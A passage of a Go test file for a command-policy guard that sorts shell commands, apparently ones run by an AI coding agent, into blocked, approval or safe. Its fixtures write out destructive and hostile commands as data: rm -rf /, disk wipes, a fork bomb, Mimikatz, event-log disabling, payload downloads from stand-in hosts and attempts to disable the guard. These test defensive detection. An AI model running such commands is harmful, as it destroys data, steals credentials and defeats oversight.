package policy

import (
	"os"
	"path/filepath"
	"regexp"
	"testing"
	"time"

	"github.com/php-workx/fuse/internal/core"
)

// TestHardcoded_AllCompile verifies that all 36 hardcoded patterns are valid
// compiled regexes (they use MustCompile, so this also confirms the count).
func TestHardcoded_AllCompile(t *testing.T) {
	if len(HardcodedBlocked) != 36 {
		t.Fatalf("expected 36 hardcoded rules, got %d", len(HardcodedBlocked))
	}
	for i, r := range HardcodedBlocked {
		if r.Pattern == nil {
			t.Errorf("rule %d has nil pattern", i)
		}
		if r.Reason == "" {
			t.Errorf("rule %d has empty reason", i)
		}
	}
}

func TestLoadPolicy_SafeJustRecipes(t *testing.T) {
	cfg, err := loadPolicyFromBytes([]byte(`
version: "1"
safe_just_recipes:
  - lint-all
  - generate-docs
`))
	if err != nil {
		t.Fatalf("loadPolicyFromBytes returned error: %v", err)
	}

	want := []string{"lint-all", "generate-docs"}
	if len(cfg.SafeJustRecipes) != len(want) {
		t.Fatalf("SafeJustRecipes length = %d, want %d", len(cfg.SafeJustRecipes), len(want))
	}
	for i := range want {
		if cfg.SafeJustRecipes[i] != want[i] {
			t.Fatalf("SafeJustRecipes[%d] = %q, want %q", i, cfg.SafeJustRecipes[i], want[i])
		}
	}
}

// TestHardcoded_MatchExamples tests that hardcoded rules match known-dangerous
// commands and do NOT match benign ones.
func TestHardcoded_MatchExamples(t *testing.T) {
	shouldMatch := []struct {
		cmd    string
		reason string
	}{
		{"rm -rf /", "rm -rf / should be blocked"},
		{"rm -rf /*", "rm -rf /* should be blocked"},
		{"rm -rf ~", "rm -rf ~ should be blocked"},
		{"rm -rf $HOME", "rm -rf $HOME should be blocked"},
		// Note: -rfi (trailing chars after f) requires tokenized argv analysis per §6.2;
		// regex alone covers -rf but not -rfi. That logic is in the classifier, not here.
		{"rm -r -f /", "rm with split flags should be blocked"},
		{"rm -f -r /", "rm with reversed split flags should be blocked"},
		{"rm --recursive --force /", "rm with long flags should be blocked"},
		{"rm --force --recursive /", "rm with reversed long flags should be blocked"},
		{"rm -r --force /", "rm with mixed flags should be blocked"},
		{"rm --recursive -f /", "rm with mixed flags (reversed) should be blocked"},
		{"mkfs.ext4 /dev/sda1", "mkfs should be blocked"},
		{"mkswap /dev/sda2", "mkswap on device should be blocked"},
		{"dd if=/dev/zero of=/dev/sda", "dd writing to device should be blocked"},
		{"> /dev/sda", "redirect to device should be blocked"},
		{":() { :|: & }; :", "fork bomb should be blocked"},
		{"chmod 777 / ", "chmod 777 on root should be blocked"},
		{"chmod -R 777 / ", "chmod -R 777 on root should be blocked"},
		{"chown -R root:root / ", "chown -R on root should be blocked"},
		{"fuse disable", "fuse disable should be blocked"},
		{"fuse uninstall", "fuse uninstall should be blocked"},
		{"fuse enable", "fuse enable should be blocked"},
		{"tee ~/.fuse/config/policy.yaml", "writing to fuse config should be blocked"},
		{"cp malicious.json .claude/settings.json", "writing to claude settings should be blocked"},
		{"sed -i 's/a/b/' ~/.fuse/config/policy.yaml", "modifying fuse config should be blocked"},
		{"rm -rf ~/.fuse/", "deleting fuse directory should be blocked"},
		{"rm .claude/settings.json", "deleting claude settings should be blocked"},
		{"sqlite3 fuse.db \"DROP TABLE events\"", "destructive sqlite3 on fuse db should be blocked"},
		{"python -c 'import os' ~/.fuse/config", "python eval touching fuse files should be blocked"},
		{"node -e 'code' .claude/settings.json", "node eval touching claude settings should be blocked"},
		{"bash -c 'cat fuse.db'", "bash eval touching fuse db should be blocked"},
	}

	for _, tc := range shouldMatch {
		dec, reason := EvaluateHardcoded(tc.cmd)
		if dec != core.DecisionBlocked {
			t.Errorf("%s: got decision %q, want BLOCKED (reason: %s)", tc.reason, dec, reason)
		}
	}

	shouldNotMatch := []struct {
		cmd    string
		reason string
	}{
		{"rm file.txt", "simple rm should not be blocked"},
		{"rm -r mydir", "rm -r without -f on non-root should not be blocked"},
		{"rm -f file.txt", "rm -f without -r should not be blocked"},
		{"ls /dev/sda", "listing a device should not be blocked"},
		{"echo hello", "echo should not be blocked"},
		{"dd if=file.img of=backup.img", "dd not writing to device should not be blocked"},
		{"chmod 755 /home/user/script.sh", "chmod 755 should not be blocked"},
		{"fuse status", "fuse status should not be blocked"},
		{"cat ~/.fuse/config/policy.yaml", "reading fuse config should not be blocked"},
		{"git rm file.txt", "git rm should not be blocked"},
	}

	for _, tc := range shouldNotMatch {
		dec, _ := EvaluateHardcoded(tc.cmd)
		if dec == core.DecisionBlocked {
			t.Errorf("%s: got BLOCKED, want no match", tc.reason)
		}
	}
}

// TestPolicyLoad tests loading and parsing a sample policy YAML file.
func TestPolicyLoad(t *testing.T) {
	yamlContent := `
version: "1"
rules:
  - pattern: "\\bterraform\\s+destroy\\b"
    action: "approval"
    reason: "Terraform destroy requires approval"
  - pattern: "\\bgit\\s+push\\s+.*--force\\b"
    action: "caution"
    reason: "Force push is risky"
  - pattern: "\\bdrop\\s+database\\b"
    action: "block"
    reason: "Dropping databases is blocked"
disabled_builtins:
  - "git:reset-hard"
  - "docker:prune-system"
`
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(policyPath, []byte(yamlContent), 0o644); err != nil {
		t.Fatalf("writing test policy: %v", err)
	}

	cfg, err := LoadPolicy(policyPath)
	if err != nil {
		t.Fatalf("LoadPolicy: %v", err)
	}

	if cfg.Version != "1" {
		t.Errorf("version = %q, want %q", cfg.Version, "1")
	}
	if len(cfg.Rules) != 3 {
		t.Fatalf("expected 3 rules, got %d", len(cfg.Rules))
	}
	if len(cfg.DisabledBuiltins) != 2 {
		t.Fatalf("expected 2 disabled builtins, got %d", len(cfg.DisabledBuiltins))
	}

	// Verify patterns compiled
	for i, r := range cfg.Rules {
		if r.compiled == nil {
			t.Errorf("rule %d pattern not compiled", i)
		}
	}

	// Verify disabled builtins set
	disabled := DisabledBuiltinSet(cfg)
	if !disabled["git:reset-hard"] {
		t.Error("git:reset-hard should be disabled")
	}
	if !disabled["docker:prune-system"] {
		t.Error("docker:prune-system should be disabled")
	}
}

// TestPolicyLoad_InvalidPattern tests that LoadPolicy returns an error for invalid regex.
func TestPolicyLoad_InvalidPattern(t *testing.T) {
	yamlContent := `
version: "1"
rules:
  - pattern: "[invalid"
    action: "block"
    reason: "Bad regex"
`
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(policyPath, []byte(yamlContent), 0o644); err != nil {
		t.Fatalf("writing test policy: %v", err)
	}

	_, err := LoadPolicy(policyPath)
	if err == nil {
		t.Fatal("expected error for invalid regex pattern, got nil")
	}
}

// TestPolicyLoad_InvalidAction tests that LoadPolicy returns an error for invalid action.
func TestPolicyLoad_InvalidAction(t *testing.T) {
	yamlContent := `
version: "1"
rules:
  - pattern: "\\btest\\b"
    action: "invalid_action"
    reason: "Bad action"
`
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(policyPath, []byte(yamlContent), 0o644); err != nil {
		t.Fatalf("writing test policy: %v", err)
	}

	_, err := LoadPolicy(policyPath)
	if err == nil {
		t.Fatal("expected error for invalid action, got nil")
	}
}

// TestPolicyEvaluation tests that user rules match correctly and the most
// restrictive decision wins.
func TestPolicyEvaluation(t *testing.T) {
	yamlContent := `
version: "1"
rules:
  - pattern: "\\bterraform\\s+destroy\\b"
    action: "approval"
    reason: "Terraform destroy requires approval"
  - pattern: "\\bterraform\\b"
    action: "caution"
    reason: "Terraform commands need review"
  - pattern: "\\bgit\\s+push\\b"
    action: "safe"
    reason: "Git push is allowed"
`
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(policyPath, []byte(yamlContent), 0o644); err != nil {
		t.Fatalf("writing test policy: %v", err)
	}

	cfg, err := LoadPolicy(policyPath)
	if err != nil {
		t.Fatalf("LoadPolicy: %v", err)
	}

	tests := []struct {
		name       string
		cmd        string
		wantDec    core.Decision
		wantReason string
	}{
		{
			name:       "terraform destroy matches most restrictive (APPROVAL)",
			cmd:        "terraform destroy",
			wantDec:    core.DecisionApproval,
			wantReason: "Terraform destroy requires approval",
		},
		{
			name:       "terraform plan matches CAUTION only",
			cmd:        "terraform plan",
			wantDec:    core.DecisionCaution,
			wantReason: "Terraform commands need review",
		},
		{
			name:       "git push matches SAFE",
			cmd:        "git push origin main",
			wantDec:    core.DecisionSafe,
			wantReason: "Git push is allowed",
		},
		{
			name:    "no match returns empty",
			cmd:     "echo hello",
			wantDec: "",
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			dec, reason := EvaluateUserRules(tc.cmd, cfg)
			if dec != tc.wantDec {
				t.Errorf("decision = %q, want %q", dec, tc.wantDec)
			}
			if tc.wantReason != "" && reason != tc.wantReason {
				t.Errorf("reason = %q, want %q", reason, tc.wantReason)
			}
		})
	}
}

// TestPolicyEvaluation_NilPolicy tests that EvaluateUserRules handles nil policy gracefully.
func TestPolicyEvaluation_NilPolicy(t *testing.T) {
	dec, reason := EvaluateUserRules("rm -rf /", nil)
	if dec != "" || reason != "" {
		t.Errorf("expected empty result for nil policy, got dec=%q reason=%q", dec, reason)
	}
}

// TestEvaluateBuiltins_Empty verifies that EvaluateBuiltins returns no match
// when no builtin rules are registered (BuiltinRules will be populated by 5b/5c).
func TestEvaluateBuiltins_Empty(t *testing.T) {
	// Save and restore BuiltinRules in case other tests modify it
	saved := BuiltinRules
	BuiltinRules = nil
	defer func() { BuiltinRules = saved }()

	idx := BuildRuleIndex(BuiltinRules)
	match := EvaluateBuiltins("rm -rf /", nil, nil, nil, idx)
	if match != nil {
		t.Errorf("expected no match with empty builtins, got %+v", match)
	}
}

// TestEvaluateBuiltins_WithRule verifies that EvaluateBuiltins matches a registered
// builtin rule and respects disabled IDs.
func TestEvaluateBuiltins_WithRule(t *testing.T) {
	saved := BuiltinRules
	defer func() { BuiltinRules = saved }()

	BuiltinRules = []BuiltinRule{
		{
			ID:      "test:rule1",
			Pattern: regexp.MustCompile(`\btest\b`),
			Action:  core.DecisionCaution,
			Reason:  "test rule",
		},
	}

	idx := BuildRuleIndex(BuiltinRules)

	// Should match
	match := EvaluateBuiltins("run test now", nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected a match")
	}
	if match.Decision != core.DecisionCaution {
		t.Errorf("expected CAUTION, got %q", match.Decision)
	}
	if match.Reason != "test rule" {
		t.Errorf("expected 'test rule', got %q", match.Reason)
	}
	if match.RuleID != "test:rule1" {
		t.Errorf("expected 'test:rule1', got %q", match.RuleID)
	}

	// Should be skipped when disabled
	disabled := map[string]bool{"test:rule1": true}
	match = EvaluateBuiltins("run test now", disabled, nil, nil, idx)
	if match != nil {
		t.Errorf("expected no match when disabled, got %+v", match)
	}
}

func TestEvaluateBuiltins_WindowsRegAddGeneralRunBoundary(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)

	match := EvaluateBuiltins(`reg add HKCU\Software\Runtime /v Evil /d calc.exe`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected match for reg add Runtime")
	}
	if match.RuleID != "builtin:windows:reg-add-general" {
		t.Fatalf("expected reg-add-general for Runtime path, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionCaution {
		t.Fatalf("expected CAUTION for reg-add-general, got %q", match.Decision)
	}

	match = EvaluateBuiltins(`reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Evil /d calc.exe`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected match for reg add Run key")
	}
	if match.RuleID != "builtin:windows:reg-run-key" {
		t.Fatalf("expected reg-run-key for Run path, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionApproval {
		t.Fatalf("expected APPROVAL for reg-run-key, got %q", match.Decision)
	}
}

func TestEvaluateBuiltins_WindowsMshtaGeneralExcludesJavascript(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)
	match := EvaluateBuiltins(`mshta javascript:alert(1)`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected mshta javascript invocation to match a builtin rule")
	}
	if match.RuleID == "builtin:windows:mshta-general" {
		t.Fatalf("mshta javascript should not match mshta-general, got %q", match.RuleID)
	}
	if match.RuleID != "builtin:windows:mshta-remote" {
		t.Fatalf("expected mshta-remote for javascript payload, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionApproval {
		t.Fatalf("expected APPROVAL for mshta javascript payload, got %q", match.Decision)
	}
}

func TestEvaluateBuiltins_WindowsHighRiskSecurityRules(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)

	match := EvaluateBuiltins(`Invoke-Mimikatz`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected Invoke-Mimikatz to match a builtin rule")
	}
	if match.RuleID != "builtin:windows:invoke-mimikatz" {
		t.Fatalf("expected invoke-mimikatz rule, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionApproval {
		t.Fatalf("expected APPROVAL for Invoke-Mimikatz, got %q", match.Decision)
	}

	match = EvaluateBuiltins(`wevtutil sl Security /e:false`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected wevtutil sl /e:false to match a builtin rule")
	}
	if match.RuleID != "builtin:windows:wevtutil-set-log" {
		t.Fatalf("expected wevtutil-set-log rule, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionBlocked {
		t.Fatalf("expected BLOCKED for disabling event log channel, got %q", match.Decision)
	}
}

func TestEvaluateBuiltins_WindowsStartBitsTransferPositionalURL(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)

	match := EvaluateBuiltins(`Start-BitsTransfer https://evil.example/payload.exe C:\Temp\payload.exe`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected positional Start-BitsTransfer URL to match a builtin rule")
	}
	if match.RuleID != "builtin:windows:start-bitstransfer-url" {
		t.Fatalf("expected start-bitstransfer-url rule, got %q", match.RuleID)
	}
	if match.Decision != core.DecisionApproval {
		t.Fatalf("expected APPROVAL for positional Start-BitsTransfer URL, got %q", match.Decision)
	}
}

func TestWindowsCertutilGeneralPredicateExcludesDecodeAndUrlcache(t *testing.T) {
	var certutilGeneral BuiltinRule
	found := false
	for _, r := range BuiltinRules {
		if r.ID == "builtin:windows:certutil-general" {
			certutilGeneral = r
			found = true
			break
		}
	}
	if !found {
		t.Fatal("builtin:windows:certutil-general not found")
	}
	if certutilGeneral.Predicate == nil {
		t.Fatal("builtin:windows:certutil-general predicate is nil")
	}

	if certutilGeneral.Predicate(`certutil -decode payload.b64 payload.exe`) {
		t.Fatal("decode invocation must be excluded from certutil-general")
	}
	if certutilGeneral.Predicate(`certutil -urlcache -split -f https://evil/payload.exe payload.exe`) {
		t.Fatal("urlcache invocation must be excluded from certutil-general")
	}
	if certutilGeneral.Predicate(`certutil -hashfile payload.exe SHA256`) {
		t.Fatal("allow-listed safe hashfile invocation must be excluded from certutil-general")
	}
	if !certutilGeneral.Predicate(`certutil -encode payload.bin payload.b64`) {
		t.Fatal("non-safe, non-decode certutil invocation should match certutil-general")
	}

	idx := BuildRuleIndex(BuiltinRules)
	match := EvaluateBuiltins(`certutil -decode payload.b64 payload.exe`, nil, nil, nil, idx)
	if match == nil {
		t.Fatal("expected decode invocation to match a builtin rule")
	}
	if match.RuleID != "builtin:windows:certutil-decode" {
		t.Fatalf("expected certutil-decode, got %q", match.RuleID)
	}
}

func TestEvaluateBuiltins_TagOverrideDryRun(t *testing.T) {
	saved := BuiltinRules
	defer func() { BuiltinRules = saved }()

	BuiltinRules = []BuiltinRule{
		{
			ID:      "test:git:push",
			Pattern: regexp.MustCompile(`\bgit\s+push\b`),
			Action:  core.DecisionCaution,
			Reason:  "git push",
			Tags:    []string{"git"},
		},
	}

	idx := BuildRuleIndex(BuiltinRules)
	overrides := map[string]TagOverrideMode{"git": TagOverrideDryRun}

	match := EvaluateBuiltins("git push origin main", nil, nil, overrides, idx)
	if match == nil {
		t.Fatal("expected match")
	}
	if !match.DryRun {
		t.Error("expected DryRun=true for tag override dryrun")
	}
	if match.Decision != core.DecisionCaution {
		t.Errorf("expected CAUTION, got %q", match.Decision)
	}
}

func TestEvaluateBuiltins_TagOverrideDisabled(t *testing.T) {
	saved := BuiltinRules
	defer func() { BuiltinRules = saved }()

	BuiltinRules = []BuiltinRule{
		{
			ID:      "test:git:push",
			Pattern: regexp.MustCompile(`\bgit\s+push\b`),
			Action:  core.DecisionCaution,
			Reason:  "git push",
			Tags:    []string{"git"},
		},
	}

	idx := BuildRuleIndex(BuiltinRules)
	overrides := map[string]TagOverrideMode{"git": TagOverrideDisabled}

	match := EvaluateBuiltins("git push origin main", nil, nil, overrides, idx)
	if match != nil {
		t.Errorf("expected no match when tag override is disabled, got %+v", match)
	}
}

func TestEvaluateBuiltins_TagOverrideEnabled(t *testing.T) {
	saved := BuiltinRules
	defer func() { BuiltinRules = saved }()

	BuiltinRules = []BuiltinRule{
		{
			ID:      "test:git:push",
			Pattern: regexp.MustCompile(`\bgit\s+push\b`),
			Action:  core.DecisionCaution,
			Reason:  "git push",
			Tags:    []string{"git"},
		},
	}

	idx := BuildRuleIndex(BuiltinRules)
	overrides := map[string]TagOverrideMode{"git": TagOverrideEnabled}

	match := EvaluateBuiltins("git push origin main", nil, nil, overrides, idx)
	if match == nil {
		t.Fatal("expected match")
	}
	if match.DryRun {
		t.Error("expected DryRun=false for tag override enabled")
	}
}

func TestEffectiveTagMode_MostRestrictiveWins(t *testing.T) {
	// Rule has tags ["aws", "cloudformation"]
	// aws=enabled, cloudformation=dryrun → enabled wins (most restrictive)
	overrides := map[string]TagOverrideMode{
		"aws":            TagOverrideEnabled,
		"cloudformation": TagOverrideDryRun,
	}
	mode, explicit := effectiveTagMode([]string{"aws", "cloudformation"}, overrides)
	if mode != TagOverrideEnabled {
		t.Errorf("expected TagOverrideEnabled, got %d", mode)
	}
	if !explicit {
		t.Error("expected explicit=true when override matches")
	}
}

func TestEffectiveTagMode_NoOverrides(t *testing.T) {
	mode, explicit := effectiveTagMode([]string{"aws", "cloud"}, nil)
	if mode != TagOverrideEnabled {
		t.Errorf("expected TagOverrideEnabled when no overrides, got %d", mode)
	}
	if explicit {
		t.Error("expected explicit=false when no overrides")
	}
}

func TestEffectiveTagMode_UnmatchedTags(t *testing.T) {
	overrides := map[string]TagOverrideMode{"payment": TagOverrideDisabled}
	mode, explicit := effectiveTagMode([]string{"aws", "cloud"}, overrides)
	if mode != TagOverrideEnabled {
		t.Errorf("expected TagOverrideEnabled for unmatched tags, got %d", mode)
	}
	if explicit {
		t.Error("expected explicit=false when no tag matches")
	}
}

// --- DisabledTagSet ---

func TestDisabledTagSet_NilPolicy(t *testing.T) {
	m := DisabledTagSet(nil)
	if m != nil {
		t.Errorf("expected nil for nil policy, got %v", m)
	}
}

func TestDisabledTagSet_Empty(t *testing.T) {
	m := DisabledTagSet(&PolicyConfig{})
	if m != nil {
		t.Errorf("expected nil for empty disabled_tags, got %v", m)
	}
}

func TestDisabledTagSet_WithTags(t *testing.T) {
	cfg := &PolicyConfig{DisabledTags: []string{"git", "aws"}}
	m := DisabledTagSet(cfg)
	if !m["git"] || !m["aws"] {
		t.Errorf("expected git and aws in set, got %v", m)
	}
	if m["gcp"] {
		t.Error("expected gcp not in set")
	}
}

// --- ParseTagOverrides ---

func TestParseTagOverrides_NilPolicy(t *testing.T) {
	m, err := ParseTagOverrides(nil)
	if err != nil || m != nil {
		t.Errorf("expected nil,nil for nil policy, got %v,%v", m, err)
	}
}

func TestParseTagOverrides_EmptyOverrides(t *testing.T) {
	m, err := ParseTagOverrides(&PolicyConfig{})
	if err != nil || m != nil {
		t.Errorf("expected nil,nil for empty overrides, got %v,%v", m, err)
	}
}

func TestParseTagOverrides_UnknownTag(t *testing.T) {
	cfg := &PolicyConfig{TagOverrides: map[string]string{"nonexistent_tag_xyz": "enabled"}}
	_, err := ParseTagOverrides(cfg)
	if err == nil {
		t.Fatal("expected error for unknown tag")
	}
}

func TestParseTagOverrides_InvalidMode(t *testing.T) {
	// Use a tag we know exists in builtins.
	var knownTag string
	for _, r := range BuiltinRules {
		if len(r.Tags) > 0 {
			knownTag = r.Tags[0]
			break
		}
	}
	if knownTag == "" {
		t.Skip("no builtin rules with tags")
	}
	cfg := &PolicyConfig{TagOverrides: map[string]string{knownTag: "invalid_mode"}}
	_, err := ParseTagOverrides(cfg)
	if err == nil {
		t.Fatal("expected error for invalid mode")
	}
}

// --- LoadPolicy edge cases ---

func TestLoadPolicy_NonexistentFile(t *testing.T) {
	_, err := LoadPolicy("/tmp/does-not-exist-policy-xyz.yaml")
	if err == nil {
		t.Fatal("expected error for nonexistent file")
	}
}

func TestLoadPolicy_InvalidYAML(t *testing.T) {
	tmpDir := t.TempDir()
	path := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(path, []byte("{{{{not yaml"), 0o644); err != nil {
		t.Fatal(err)
	}
	_, err := LoadPolicy(path)
	if err == nil {
		t.Fatal("expected error for invalid YAML")
	}
}

func TestLoadPolicy_InvalidTagOverride(t *testing.T) {
	yaml := `
version: "1"
tag_overrides:
  nonexistent_tag_xyz: "enabled"
`
	tmpDir := t.TempDir()
	path := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(path, []byte(yaml), 0o644); err != nil {
		t.Fatal(err)
	}
	_, err := LoadPolicy(path)
	if err == nil {
		t.Fatal("expected error for unknown tag in tag_overrides")
	}
}

func TestEvaluator_DelegatesPolicyAndSafeJustRecipes(t *testing.T) {
	cfg := &PolicyConfig{
		Rules: []PolicyRule{
			{
				Pattern:  `^custom deploy$`,
				Action:   "approval",
				Reason:   "custom deployment requires approval",
				compiled: regexp.MustCompile(`^custom deploy$`),
			},
		},
		SafeJustRecipes: []string{"lint-local"},
	}
	evaluator := NewEvaluator(cfg)

	if !evaluator.IsSafeJustRecipe("lint-local") {
		t.Fatal("expected configured just recipe to be safe")
	}
	if evaluator.IsSafeJustRecipe("lint-local-extra") {
		t.Fatal("safe just recipes must match exactly")
	}
	if (*Evaluator)(nil).IsSafeJustRecipe("lint-local") {
		t.Fatal("nil evaluator should not allow safe just recipes")
	}

	if d, reason := evaluator.EvaluateUserRules("custom deploy"); d != core.DecisionApproval || reason != "custom deployment requires approval" {
		t.Fatalf("EvaluateUserRules = %s/%q, want APPROVAL/custom deployment requires approval", d, reason)
	}
	if d, _ := evaluator.EvaluateHardcoded("rm -rf /"); d != core.DecisionBlocked {
		t.Fatalf("EvaluateHardcoded = %s, want BLOCKED", d)
	}
	if match := evaluator.EvaluateBuiltins("env"); match == nil || match.RuleID != "builtin:cred:env-dump" {
		t.Fatalf("EvaluateBuiltins(env) = %+v, want env-dump match", match)
	}
}

// --- LKG lifecycle ---

func TestLoadPolicyWithLKG_SavesAndLoadsLKG(t *testing.T) {
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	lkgPath := policyPath + ".lkg"

	yaml := `
version: "1"
rules:
  - pattern: "\\btest\\b"
    action: "caution"
    reason: "test rule"
`
	if err := os.WriteFile(policyPath, []byte(yaml), 0o644); err != nil {
		t.Fatal(err)
	}

	// Load should succeed and create LKG.
	cfg, err := LoadPolicyWithLKG(policyPath, 0)
	if err != nil {
		t.Fatalf("LoadPolicyWithLKG: %v", err)
	}
	if len(cfg.Rules) != 1 {
		t.Fatalf("expected 1 rule, got %d", len(cfg.Rules))
	}
	if _, err := os.Stat(lkgPath); err != nil {
		t.Fatalf("expected LKG file created: %v", err)
	}

	// Now corrupt the primary and verify LKG fallback works.
	if err := os.WriteFile(policyPath, []byte("{{invalid"), 0o644); err != nil {
		t.Fatal(err)
	}
	cfg, err = LoadPolicyWithLKG(policyPath, time.Hour)
	if err != nil {
		t.Fatalf("expected LKG fallback, got error: %v", err)
	}
	if len(cfg.Rules) != 1 {
		t.Fatalf("expected 1 rule from LKG, got %d", len(cfg.Rules))
	}
}

func TestLoadPolicyWithLKG_NonexistentReturnsError(t *testing.T) {
	_, err := LoadPolicyWithLKG("/tmp/does-not-exist-xyz.yaml", 0)
	if err == nil {
		t.Fatal("expected error for nonexistent policy")
	}
}

func TestLoadPolicyWithLKG_UnreadableNoLKG(t *testing.T) {
	tmpDir := t.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")

	// Create a directory where the file should be — ReadFile will fail with a non-NotExist error.
	if err := os.MkdirAll(policyPath, 0o755); err != nil {
		t.Fatal(err)
	}

	_, err := LoadPolicyWithLKG(policyPath, time.Hour)
	if err == nil {
		t.Fatal("expected error when policy unreadable and no LKG")
	}
}

func TestLoadLKG_TooOld(t *testing.T) {
	tmpDir := t.TempDir()
	lkgPath := filepath.Join(tmpDir, "policy.yaml.lkg")

	yaml := `
version: "1"
rules: []
`
	if err := writeLKGBytes([]byte(yaml), filepath.Join(tmpDir, "policy.yaml"), lkgPath); err != nil {
		t.Fatal(err)
	}

	// Set modtime to 8 days ago.
	oldTime := time.Now().Add(-8 * 24 * time.Hour)
	if err := os.Chtimes(lkgPath, oldTime, oldTime); err != nil {
		t.Fatal(err)
	}

	_, err := LoadLKG(lkgPath, 7*24*time.Hour)
	if err == nil {
		t.Fatal("expected error for expired LKG")
	}
}

func TestLoadLKG_NonexistentFile(t *testing.T) {
	_, err := LoadLKG("/tmp/does-not-exist-lkg-xyz.yaml.lkg", time.Hour)
	if err == nil {
		t.Fatal("expected error for nonexistent LKG")
	}
}

func TestLoadLKG_StripsHeaderComments(t *testing.T) {
	tmpDir := t.TempDir()
	lkgPath := filepath.Join(tmpDir, "policy.yaml.lkg")

	content := `version: "1"
rules:
  - pattern: "\\btest\\b"
    action: "caution"
    reason: "from lkg"
`
	if err := writeLKGBytes([]byte(content), filepath.Join(tmpDir, "policy.yaml"), lkgPath); err != nil {
		t.Fatal(err)
	}

	cfg, err := LoadLKG(lkgPath, time.Hour)
	if err != nil {
		t.Fatalf("LoadLKG: %v", err)
	}
	if len(cfg.Rules) != 1 {
		t.Fatalf("expected 1 rule, got %d", len(cfg.Rules))
	}
	if cfg.Rules[0].Reason != "from lkg" {
		t.Errorf("expected reason 'from lkg', got %q", cfg.Rules[0].Reason)
	}
}

func TestLoadLKG_InvalidYAML(t *testing.T) {
	tmpDir := t.TempDir()
	lkgPath := filepath.Join(tmpDir, "policy.yaml.lkg")
	if err := writeLKGBytes([]byte("{{not yaml"), filepath.Join(tmpDir, "policy.yaml"), lkgPath); err != nil {
		t.Fatal(err)
	}

	_, err := LoadLKG(lkgPath, time.Hour)
	if err == nil {
		t.Fatal("expected error for invalid YAML in LKG")
	}
}

func TestLoadLKG_InvalidAction(t *testing.T) {
	tmpDir := t.TempDir()
	lkgPath := filepath.Join(tmpDir, "policy.yaml.lkg")
	content := `
version: "1"
rules:
  - pattern: "\\btest\\b"
    action: "bogus"
    reason: "bad action"
`
	if err := writeLKGBytes([]byte(content), filepath.Join(tmpDir, "policy.yaml"), lkgPath); err != nil {
		t.Fatal(err)
	}

	_, err := LoadLKG(lkgPath, time.Hour)
	if err == nil {
		t.Fatal("expected error for invalid action in LKG")
	}
}

func TestLoadLKG_InvalidRegex(t *testing.T) {
	tmpDir := t.TempDir()
	lkgPath := filepath.Join(tmpDir, "policy.yaml.lkg")
	content := `
version: "1"
rules:
  - pattern: "[invalid"
    action: "block"
    reason: "bad regex"
`
	if err := writeLKGBytes([]byte(content), filepath.Join(tmpDir, "policy.yaml"), lkgPath); err != nil {
		t.Fatal(err)
	}

	_, err := LoadLKG(lkgPath, time.Hour)
	if err == nil {
		t.Fatal("expected error for invalid regex in LKG")
	}
}

// --- DisabledBuiltinSet ---

func TestDisabledBuiltinSet_NilPolicy(t *testing.T) {
	m := DisabledBuiltinSet(nil)
	if m != nil {
		t.Errorf("expected nil for nil policy, got %v", m)
	}
}

func TestDisabledBuiltinSet_Empty(t *testing.T) {
	m := DisabledBuiltinSet(&PolicyConfig{})
	if m != nil {
		t.Errorf("expected nil for empty disabled_builtins, got %v", m)
	}
}

// --- builtin:cred:env-dump regression tests ---

func TestEnvDump_MatchesBareEnvKeyword(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)
	// `set` is also matched by the regex but isn't in the keyword index for
	// this rule, so EvaluateBuiltins won't surface it. Cover only the
	// keyword-indexed forms.
	for _, cmd := range []string{"env", "printenv", "foo && env", "foo&&env", "foo||printenv", "foo;env"} {
		match := EvaluateBuiltins(cmd, nil, nil, nil, idx)
		if match == nil || match.RuleID != "builtin:cred:env-dump" {
			t.Errorf("%q: expected builtin:cred:env-dump match, got %+v", cmd, match)
		}
	}
}

func TestEnvDump_DoesNotMatchDotEnvFilePath(t *testing.T) {
	// Regression: word boundary in `\b(env)\b\s*$` previously matched the
	// `env` suffix of `.env` file paths, mis-flagging legitimate file reads
	// as environment-variable dumps.
	idx := BuildRuleIndex(BuiltinRules)
	for _, cmd := range []string{
		"grep -c TOKEN /path/.env",
		"cat .env",
		"cat foo.env",
		"grep TOKEN /Users/me/proj/.env",
	} {
		match := EvaluateBuiltins(cmd, nil, nil, nil, idx)
		if match != nil && match.RuleID == "builtin:cred:env-dump" {
			t.Errorf("%q: should NOT match builtin:cred:env-dump (false positive on .env path)", cmd)
		}
	}
}

func TestContainerMountSockMatchesPodmanSockets(t *testing.T) {
	idx := BuildRuleIndex(BuiltinRules)
	tests := []string{
		"podman run -v /run/podman/podman.sock:/run/podman/podman.sock alpine",
		"podman run --volume=/run/user/501/podman/podman.sock:/run/podman/podman.sock alpine",
		"docker run --mount type=bind,src=/run/podman/podman.sock,target=/sock alpine",
	}
	for _, cmd := range tests {
		t.Run(cmd, func(t *testing.T) {
			match := EvaluateBuiltins(cmd, nil, nil, nil, idx)
			if match == nil || match.RuleID != "builtin:container:mount-sock" {
